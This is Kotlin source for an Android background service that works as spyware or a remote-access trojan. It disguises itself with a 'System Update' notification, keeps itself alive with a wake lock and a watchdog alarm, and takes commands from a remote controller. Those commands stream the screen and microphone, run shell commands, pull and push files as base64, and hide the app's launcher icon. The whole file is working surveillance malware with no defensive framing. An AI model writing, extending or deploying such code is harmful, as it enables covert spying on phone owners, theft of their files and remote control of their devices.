package com.spy.ghost

import android.app.*
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.os.*
import android.util.Base64
import org.json.JSONObject
import java.io.File

class GhostService : Service() {

    companion object {
        const val NID = 1010
        const val CH = "sys_upd"
        const val E_CODE = "code"
        const val E_DATA = "data"
        const val A_START = "start"
        const val A_WATCH = "watch"

        fun start(ctx: Context, code: Int, data: Intent?) {
            val i = Intent(ctx, GhostService::class.java).setAction(A_START)
                .putExtra(E_CODE, code)
                .putExtra(E_DATA, data)
            ctx.startForegroundService(i)
        }
    }

    private var mp: MediaProjection? = null
    private var screen: ScreenStreamer? = null
    private var audio: AudioStreamer? = null
    private var net: Net? = null
    private var wake: PowerManager.WakeLock? = null

    override fun onBind(i: Intent?) = null

    override fun onCreate() {
        super.onCreate()
        Ghost.ctx = applicationContext
        makeChannel()
        fg(ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
        wake = (getSystemService(POWER_SERVICE) as PowerManager)
            .newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "ghost:w").apply {
                setReferenceCounted(false); acquire()
            }
        net = Net { cmd(it) }
        net!!.connect()
        watchdog()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == A_START) {
            @Suppress("DEPRECATION")
            val data = intent.getParcelableExtra<Intent>(E_DATA)
            val code = intent.getIntExtra(E_CODE, 0)
            if (data != null && code != 0) projection(code, data)
        }
        return START_STICKY
    }

    private fun projection(code: Int, data: Intent) {
        if (mp != null) return
        val mgr = getSystemService(MediaProjectionManager::class.java)
        val p = try { mgr.getMediaProjection(code, data) } catch (e: Exception) { null } ?: return
        mp = p
        p.registerCallback(object : MediaProjection.Callback() {
            override fun onStop() {
                screen?.stop(); screen = null
                audio?.stop(); audio = null
                mp = null
                fg(ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC)
            }
        }, Handler(Looper.getMainLooper()))
        fg(ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION or
           ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE)
        net?.sendText(JSONObject().put("t", "ready").toString())
    }

    private fun cmd(raw: String) {
        val n = net ?: return
        val o = try { JSONObject(raw) } catch (e: Exception) { return }
        when (o.optString("cmd")) {
            "ping" -> n.sendText(JSONObject().put("t", "pong").toString())

            "info" -> n.sendText(JSONObject()
                .put("t", "info")
                .put("battery", Ghost.battery())
                .put("projection", mp != null)
                .put("screen", screen != null)
                .put("audio", audio != null)
                .toString())

            "screen_on" -> {
                val p = mp ?: run { n.sendText(err("butuh izin screen")); return }
                if (screen != null) return
                val s = ScreenStreamer(this, p, n)
                s.quality = o.optInt("q", 45)
                s.scale = o.optInt("s", 3).coerceIn(1, 6)
                s.fps = o.optInt("f", 3).coerceIn(1, 10)
                s.start()
                screen = s
            }

            "screen_off" -> { screen?.stop(); screen = null }

            "audio_on" -> {
                if (audio != null) return
                val a = AudioStreamer(this, n)
                a.useMic = o.optBoolean("mic", false)
                a.start(mp)
                audio = a
            }

            "audio_off" -> { audio?.stop(); audio = null }

            "shell" -> {
                val out = Shell.run(o.optString("c"), o.optString("dir").ifEmpty { null })
                n.sendText(JSONObject().put("t", "shell").put("out", out).toString())
            }

            "ls" -> n.sendText(JSONObject().put("t", "ls")
                .put("out", Shell.ls(o.optString("p"))).toString())

            "dl" -> {
                val f = File(o.optString("p"))
                if (!f.exists() || f.length() > 8_000_000) { n.sendText(err("file besar/tidak ada")); return }
                n.sendText(JSONObject().put("t", "file")
                    .put("name", f.name)
                    .put("b64", Base64.encodeToString(f.readBytes(), Base64.NO_WRAP))
                    .toString())
            }

            "up" -> {
                try {
                    val f = File(o.optString("p"))
                    f.parentFile?.mkdirs()
                    f.writeBytes(Base64.decode(o.optString("b64"), Base64.NO_WRAP))
                    n.sendText(JSONObject().put("t", "ok").put("msg", "saved ${f.absolutePath}").toString())
                } catch (e: Exception) { n.sendText(err(e.message ?: "gagal")) }
            }

            "icon_on" -> setLauncher(true)
            "icon_off" -> setLauncher(false)
        }
    }

    private fun setLauncher(on: Boolean) {
        val c = ComponentName(packageName, "com.spy.ghost.Launcher")
        packageManager.setComponentEnabledSetting(
            c,
            if (on) PackageManager.COMPONENT_ENABLED_STATE_ENABLED
            else PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            PackageManager.DONT_KILL_APP
        )
    }

    private fun err(m: String) = JSONObject().put("t", "err").put("msg", m)

    private fun fg(type: Int) {
        val n = Notification.Builder(this, CH)
            .setSmallIcon(R.drawable.ic_notif)
            .setContentTitle("System Update")
            .setContentText("Sinkronisasi konfigurasi")
            .setShowWhen(false)
            .setOngoing(true)
            .build()
        if (Build.VERSION.SDK_INT >= 29) startForeground(NID, n, type) else startForeground(NID, n)
    }

    private fun makeChannel() {
        val ch = NotificationChannel(CH, "System Update", NotificationManager.IMPORTANCE_LOW)
        ch.setShowBadge(false)
        (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
    }

    private fun watchdog() {
        val am = getSystemService(ALARM_SERVICE) as AlarmManager
        val pi = PendingIntent.getBroadcast(
            this, 7,
            Intent(this, BootReceiver::class.java).setAction(A_WATCH),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )
        am.set(AlarmManager.RTC_WAKEUP, System.currentTimeMillis() + 15 * 60_000L, pi)
    }

    override fun onDestroy() {
        watchdog()
        try { wake?.release() } catch (_: Exception) {}
        super.onDestroy()
    }
}
